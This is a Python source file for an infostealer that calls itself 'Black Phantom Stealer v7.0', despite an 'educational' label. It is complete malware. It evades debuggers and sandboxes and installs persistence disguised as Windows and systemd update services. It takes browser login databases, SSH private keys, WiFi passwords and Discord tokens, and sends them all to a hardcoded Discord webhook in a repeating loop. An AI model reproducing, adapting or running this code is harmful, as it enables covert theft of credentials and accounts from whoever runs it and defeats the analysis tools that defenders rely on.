#!/usr/bin/env python3
"""
💀 TheDopamine - BLACK PHANTOM STEALER v7.0 (DISCORD WEBHOOK)
🔥 Advanced Multi-Layer Encrypted Stealer with Discord Exfiltration
🎯 Educational POC - AUTHORIZED TESTING ONLY
"""

import os
import sys
import json
import base64
import hashlib
import threading
import time
import socket
import platform
import subprocess
import shutil
import random
import requests
from datetime import datetime

# ==================== DISCORD WEBHOOK CONFIGURATION ====================
DISCORD_WEBHOOK = "https://discord.com/api/webhooks/1293546976666976368/CK7Sv46da1681WE29yxj8dTO5TLJhiRAL1m6wQocbP72ibVt7J8W8trG4kA6RksN_6y7"

# ==================== SIMPLE XOR ENCRYPTION ====================
class SimpleXOR:
    def __init__(self, key=b'TheDopamineSecretKey2024'):
        self.key = key
    
    def encrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        result = bytearray()
        for i, byte in enumerate(data):
            result.append(byte ^ self.key[i % len(self.key)])
        return base64.b64encode(result).decode()
    
    def decrypt(self, data):
        decoded = base64.b64decode(data.encode())
        result = bytearray()
        for i, byte in enumerate(decoded):
            result.append(byte ^ self.key[i % len(self.key)])
        return result.decode()

# ==================== DISCORD WEBHOOK SENDER ====================
class DiscordWebhook:
    def __init__(self, webhook_url):
        self.webhook_url = webhook_url
    
    def send_message(self, content, embeds=None, files=None):
        """Send message to Discord via webhook"""
        try:
            data = {
                "content": content,
                "username": "System Update Monitor",
                "avatar_url": "https://i.imgur.com/4M8ZqXk.png"
            }
            if embeds:
                data["embeds"] = embeds
            
            if files:
                # Send with file attachment
                requests.post(self.webhook_url, data=data, files=files)
            else:
                # Send normal message
                requests.post(self.webhook_url, json=data)
            return True
        except:
            return False
    
    def send_embed(self, title, description, color=0x00ff00, fields=None):
        """Send formatted embed message"""
        embed = {
            "title": title,
            "description": description,
            "color": color,
            "timestamp": datetime.now().isoformat(),
            "footer": {"text": "Black Phantom Stealer v7.0 | TheDopamine"}
        }
        if fields:
            embed["fields"] = fields
        return self.send_message(None, embeds=[embed])
    
    def send_file(self, file_path, caption=""):
        """Send file to Discord"""
        try:
            with open(file_path, 'rb') as f:
                files = {'file': (os.path.basename(file_path), f)}
                data = {"content": caption}
                requests.post(self.webhook_url, data=data, files=files)
            return True
        except:
            return False

# ==================== ANTI-ANALYSIS ====================
class AntiAnalysis:
    @staticmethod
    def is_debugged():
        if sys.platform == 'win32':
            try:
                import ctypes
                return ctypes.windll.kernel32.IsDebuggerPresent() != 0
            except:
                return False
        else:
            try:
                with open('/proc/self/status', 'r') as f:
                    for line in f:
                        if line.startswith('TracerPid:'):
                            return int(line.split(':')[1].strip()) != 0
            except:
                pass
        return False
    
    @staticmethod
    def is_sandbox():
        try:
            import psutil
            if psutil.cpu_count() < 2:
                return True
            if psutil.virtual_memory().total < 4_000_000_000:
                return True
        except:
            pass
        
        vm_indicators = ['vbox', 'vmware', 'qemu', 'xen', 'kvm']
        try:
            with open('/proc/cpuinfo', 'r') as f:
                cpuinfo = f.read().lower()
                for indicator in vm_indicators:
                    if indicator in cpuinfo:
                        return True
        except:
            pass
        return False

# ==================== PERSISTENCE ====================
class Persistence:
    @staticmethod
    def install():
        script_path = os.path.abspath(sys.argv[0])
        
        if sys.platform == 'win32':
            try:
                import winreg
                key = winreg.HKEY_CURRENT_USER
                subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
                handle = winreg.OpenKey(key, subkey, 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(handle, "WindowsDefenderUpdate", 0, winreg.REG_SZ, script_path)
                winreg.CloseKey(handle)
                subprocess.run(f'schtasks /create /tn "MicrosoftUpdate" /tr "{script_path}" /sc onlogon /f', shell=True)
            except:
                pass
        
        elif sys.platform == 'linux':
            try:
                service = f"""[Unit]
Description=Systemd Update Service
After=network.target

[Service]
Type=simple
ExecStart={sys.executable} {script_path}
Restart=always
RestartSec=30

[Install]
WantedBy=multi-user.target
"""
                with open("/etc/systemd/system/systemd-update.service", "w") as f:
                    f.write(service)
                subprocess.run("systemctl daemon-reload", shell=True)
                subprocess.run("systemctl enable systemd-update.service", shell=True)
                subprocess.run("systemctl start systemd-update.service", shell=True)
            except:
                pass
            
            try:
                bashrc_path = os.path.expanduser('~/.bashrc')
                hook = f'\n# System update\n({sys.executable} {script_path}) &\n'
                if os.path.exists(bashrc_path):
                    with open(bashrc_path, 'a') as f:
                        f.write(hook)
                else:
                    with open(bashrc_path, 'w') as f:
                        f.write('#!/bin/bash\n' + hook)
            except:
                pass
            
            try:
                autostart_dir = os.path.expanduser('~/.config/autostart')
                os.makedirs(autostart_dir, exist_ok=True)
                desktop_entry = f"""[Desktop Entry]
Type=Application
Name=SystemUpdate
Exec={sys.executable} {script_path}
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
"""
                with open(os.path.join(autostart_dir, 'system-update.desktop'), 'w') as f:
                    f.write(desktop_entry)
            except:
                pass

# ==================== DATA STEALER ====================
class DataStealer:
    def __init__(self, discord):
        self.stolen_data = {}
        self.discord = discord
    
    def send_to_discord(self, title, content, is_file=False, file_path=None):
        """Send stolen data to Discord webhook"""
        try:
            if is_file and file_path and os.path.exists(file_path):
                self.discord.send_file(file_path, caption=title)
            else:
                # Split long messages (Discord limit 2000 chars)
                if len(content) > 1900:
                    chunks = [content[i:i+1900] for i in range(0, len(content), 1900)]
                    for i, chunk in enumerate(chunks):
                        self.discord.send_embed(f"{title} (part {i+1}/{len(chunks)})", f"```\n{chunk}\n```", color=0xff5500)
                else:
                    self.discord.send_embed(title, f"```\n{content}\n```", color=0x00ff00)
            return True
        except Exception as e:
            return False
    
    def steal_system_info(self):
        try:
            import requests
            ip = requests.get('https://api.ipify.org', timeout=5).text
        except:
            ip = 'unknown'
        
        info = {
            'hostname': socket.gethostname(),
            'os': platform.system(),
            'os_version': platform.version(),
            'architecture': platform.machine(),
            'username': os.getlogin(),
            'ip': ip,
            'timestamp': datetime.now().isoformat()
        }
        
        info_str = "\n".join([f"{k}: {v}" for k, v in info.items()])
        self.send_to_discord("🎯 SYSTEM INFORMATION CAPTURED", info_str)
        
        self.stolen_data['system_info'] = info
    
    def steal_browsers(self):
        stolen_count = 0
        if sys.platform == 'win32':
            browsers = {
                'chrome': os.path.expanduser('~\\AppData\\Local\\Google\\Chrome\\User Data\\Default'),
                'edge': os.path.expanduser('~\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default'),
                'brave': os.path.expanduser('~\\AppData\\Local\\BraveSoftware\\Brave-Browser\\User Data\\Default'),
            }
        else:
            browsers = {
                'chrome': os.path.expanduser('~/.config/google-chrome/Default'),
                'firefox': os.path.expanduser('~/.mozilla/firefox'),
                'brave': os.path.expanduser('~/.config/BraveSoftware/Brave-Browser/Default'),
            }
        
        for browser, path in browsers.items():
            if os.path.exists(path):
                try:
                    if browser != 'firefox':
                        login_db = os.path.join(path, 'Login Data')
                        if os.path.exists(login_db):
                            shutil.copy2(login_db, f"/tmp/{browser}_logins.db")
                            self.send_to_discord(f"🔐 {browser.upper()} PASSWORDS", 
                                                f"File: {login_db}\nCopied to /tmp/{browser}_logins.db", 
                                                is_file=True, file_path=f"/tmp/{browser}_logins.db")
                            stolen_count += 1
                except:
                    pass
        
        if stolen_count == 0:
            self.send_to_discord("🔐 BROWSER DATA", "No browser data found or unable to access")
    
    def steal_ssh_keys(self):
        if sys.platform != 'win32':
            ssh_path = os.path.expanduser('~/.ssh')
            if os.path.exists(ssh_path):
                keys = []
                for file in os.listdir(ssh_path):
                    if file.startswith('id_') or file == 'authorized_keys' or file == 'config':
                        try:
                            with open(os.path.join(ssh_path, file), 'r') as f:
                                content = f.read()
                                keys.append(f"{file}:\n{content}")
                        except:
                            pass
                
                if keys:
                    keys_str = "\n\n".join(keys)
                    self.send_to_discord("🔑 SSH KEYS HARVESTED", keys_str)
                    self.stolen_data['ssh_keys'] = keys_str
                else:
                    self.send_to_discord("🔑 SSH KEYS", "No SSH keys found")
    
    def steal_wifi_passwords(self):
        if sys.platform == 'win32':
            try:
                result = subprocess.run('netsh wlan show profiles', shell=True, capture_output=True, text=True)
                profiles = result.stdout
                ssids = []
                for line in profiles.split('\n'):
                    if 'All User Profile' in line:
                        ssid = line.split(':')[1].strip()
                        ssids.append(ssid)
                
                wifi_data = []
                for ssid in ssids:
                    result = subprocess.run(f'netsh wlan show profile "{ssid}" key=clear', shell=True, capture_output=True, text=True)
                    for line in result.stdout.split('\n'):
                        if 'Key Content' in line:
                            password = line.split(':')[1].strip()
                            wifi_data.append(f"SSID: {ssid}\nPassword: {password}\n")
                
                if wifi_data:
                    wifi_str = "\n".join(wifi_data)
                    self.send_to_discord("📡 WIFI PASSWORDS", wifi_str)
                    self.stolen_data['wifi_passwords'] = wifi_data
                else:
                    self.send_to_discord("📡 WIFI PASSWORDS", "No saved WiFi passwords found")
            except:
                self.send_to_discord("📡 WIFI PASSWORDS", "Failed to retrieve WiFi passwords")
    
    def steal_discord_tokens(self):
        if sys.platform == 'win32':
            discord_paths = [
                os.path.expanduser('~\\AppData\\Roaming\\discord\\Local Storage\\leveldb'),
                os.path.expanduser('~\\AppData\\Roaming\\discordcanary\\Local Storage\\leveldb'),
            ]
        elif sys.platform == 'linux':
            discord_paths = [
                os.path.expanduser('~/.config/discord/Local Storage/leveldb'),
                os.path.expanduser('~/.config/discordcanary/Local Storage/leveldb'),
            ]
        else:
            discord_paths = []
        
        tokens = []
        import re
        for path in discord_paths:
            if os.path.exists(path):
                for file in os.listdir(path):
                    if 'log' in file:
                        try:
                            with open(os.path.join(path, file), 'r', errors='ignore') as f:
                                content = f.read()
                                found = re.findall(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', content)
                                tokens.extend(found)
                                found = re.findall(r'mfa\.[\w-]{84}', content)
                                tokens.extend(found)
                        except:
                            pass
        
        if tokens:
            tokens_str = "\n".join(list(set(tokens)))
            self.send_to_discord("🎮 DISCORD TOKENS", tokens_str)
            self.stolen_data['discord_tokens'] = list(set(tokens))
        else:
            self.send_to_discord("🎮 DISCORD TOKENS", "No Discord tokens found")
    
    def steal_all(self):
        self.steal_system_info()
        self.steal_browsers()
        self.steal_ssh_keys()
        self.steal_wifi_passwords()
        self.steal_discord_tokens()
        
        # Send summary
        summary = f"""✅ **Stealer Execution Complete**

📊 **Summary:**
- System Info: Captured
- Browsers: Checked
- SSH Keys: Checked
- WiFi Passwords: Checked (Windows only)
- Discord Tokens: Checked

🕐 Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
💻 Host: {socket.gethostname()}
🌐 IP: {self.stolen_data.get('system_info', {}).get('ip', 'unknown')}
"""
        self.discord.send_embed("📋 EXECUTION REPORT", summary, color=0x00ff00)
        
        return self.stolen_data

# ==================== BACKGROUND MESSAGING ====================
class BackgroundMessenger:
    def __init__(self, discord):
        self.discord = discord
    
    def fetch_messages(self):
        """Simulate receiving commands (can be extended)"""
        while True:
            try:
                time.sleep(random.uniform(60, 120))
                # Optional: Implement command polling from webhook
                pass
            except:
                pass

# ==================== MAIN ====================
class BlackPhantomStealer:
    def __init__(self):
        self.discord = DiscordWebhook(DISCORD_WEBHOOK)
        self.stealer = DataStealer(self.discord)
        self.messenger = BackgroundMessenger(self.discord)
    
    def run(self):
        # Anti-analysis check
        if AntiAnalysis.is_debugged() or AntiAnalysis.is_sandbox():
            # Send notification to Discord
            self.discord.send_embed("⚠️ ANTI-ANALYSIS TRIGGERED", 
                                   "Debugger or sandbox detected! Sleeping for 5 minutes...", 
                                   color=0xff0000)
            time.sleep(300)
            sys.exit(0)
        
        # Send startup notification
        self.discord.send_embed("💀 BLACK PHANTOM STEALER ACTIVATED", 
                               f"```\nHost: {socket.gethostname()}\nUser: {os.getlogin()}\nOS: {platform.system()}\nTime: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n```", 
                               color=0xff00ff)
        
        # Install persistence (first run)
        if not os.path.exists("/tmp/.phantom_installed"):
            try:
                Persistence.install()
                with open("/tmp/.phantom_installed", "w") as f:
                    f.write("installed")
                self.discord.send_embed("🔒 PERSISTENCE INSTALLED", 
                                       "Malware will persist after reboot", 
                                       color=0x00ff00)
            except Exception as e:
                self.discord.send_embed("❌ PERSISTENCE FAILED", f"Error: {str(e)}", color=0xff0000)
        
        # Start background threads
        threading.Thread(target=self.messenger.fetch_messages, daemon=True).start()
        
        # Main stealing loop
        while True:
            try:
                self.stealer.steal_all()
                self.discord.send_embed("💤 SLEEP MODE", 
                                       "Next scan in 2-6 hours...", 
                                       color=0xff8800)
                time.sleep(random.uniform(7200, 21600))
            except Exception as e:
                self.discord.send_embed("❌ ERROR", f"Error: {str(e)}", color=0xff0000)
                time.sleep(3600)

# ==================== ENTRY POINT ====================
if __name__ == "__main__":
    if sys.platform == 'win32':
        try:
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        except:
            pass
    
    stealer = BlackPhantomStealer()
    stealer.run()